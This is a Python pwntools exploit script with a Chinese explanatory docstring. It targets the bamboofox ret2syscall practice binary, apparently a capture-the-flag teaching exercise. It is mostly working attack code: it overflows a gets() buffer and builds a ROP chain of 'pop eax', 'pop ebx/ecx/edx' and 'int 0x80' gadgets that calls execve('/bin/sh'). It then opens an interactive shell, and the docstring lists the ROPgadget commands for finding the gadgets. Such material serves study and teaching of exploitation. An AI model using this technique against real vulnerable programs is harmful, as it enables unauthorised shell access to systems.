#!/usr/bin/env python3
"""
ret2syscall — 利用 ROP gadget 构造系统调用
==========================================
程序：bamboofox 提供的 ret2syscall（32 位 i386 ELF）

漏洞：main() 中 gets() 栈溢出。
利用：
  - 程序无 system() 调用，NX 开启，不能直接执行 shellcode
  - 通过 ROP gadget 设置寄存器，直接调用 Linux 系统调用 execve("/bin/sh", NULL, NULL)

保护状态（checksec）:
  Arch:    i386-32-little
  RELRO:   Partial RELRO
  Stack:   No canary found
  NX:      NX enabled  ← 关键：不能执行数据段代码
  PIE:     No PIE

IA-32 Linux 系统调用约定：
  - 系统调用号放在 eax
  - 参数 1-6 分别放在 ebx、ecx、edx、esi、edi、ebp
  - 通过 int 0x80 触发系统调用

execve("/bin/sh", NULL, NULL) 对应：
  - eax = 11 (SYS_execve)
  - ebx = "/bin/sh" 字符串地址
  - ecx = 0
  - edx = 0

ROP 链构造步骤：
  1. 找到 "pop eax; ret" gadget 和 "pop ebx; pop ecx; pop edx; ret" gadget
  2. 找到 "/bin/sh" 字符串（通常在 .rodata 段）
  3. 找到 "int 0x80" 指令
  4. 构造栈布局：
       [padding to ret addr]
       [pop eax; ret] [11]
       [pop ebx; pop ecx; pop edx; ret] [addr("/bin/sh")] [0] [0]
       [int 0x80]

工具：
  - ROPgadget --binary ret2syscall --only "pop|ret"
  - ROPgadget --binary ret2syscall --string "/bin/sh"
  - ROPgadget --binary ret2syscall --only "int"
"""

from pwn import *

BINARY = './binaries/ret2syscall'

def exploit():
    elf = ELF(BINARY)
    p = process(BINARY)

    # 通过 ROPgadget 或手工分析找到的地址（示例，需实际调整）:
    # ROPgadget --binary ret2syscall --only "pop|ret"
    # ROPgadget --binary ret2syscall --string "/bin/sh"
    # ROPgadget --binary ret2syscall --only "int"

    # 以下地址仅为示例，需根据实际二进制调整
    pop_eax_ret = 0x080bb196    # pop eax; ret
    pop_ebx_ecx_edx_ret = 0x0806eb90  # pop ebx; pop ecx; pop edx; ret
    int_0x80 = 0x08049421       # int 0x80
    binsh_addr = 0x080be408     # "/bin/sh" 字符串地址

    offset = 0x6c + 4

    payload = flat([
        b'A' * offset,
        pop_eax_ret, 11,                      # eax = 11 (execve)
        pop_ebx_ecx_edx_ret, binsh_addr, 0, 0,  # ebx = "/bin/sh", ecx = edx = 0
        int_0x80                              # trigger syscall
    ])

    log.info(f"ROP chain built, payload length: {len(payload)}")
    p.recvuntil(b'know anything?')
    p.sendline(payload)
    p.interactive()

if __name__ == '__main__':
    exploit()
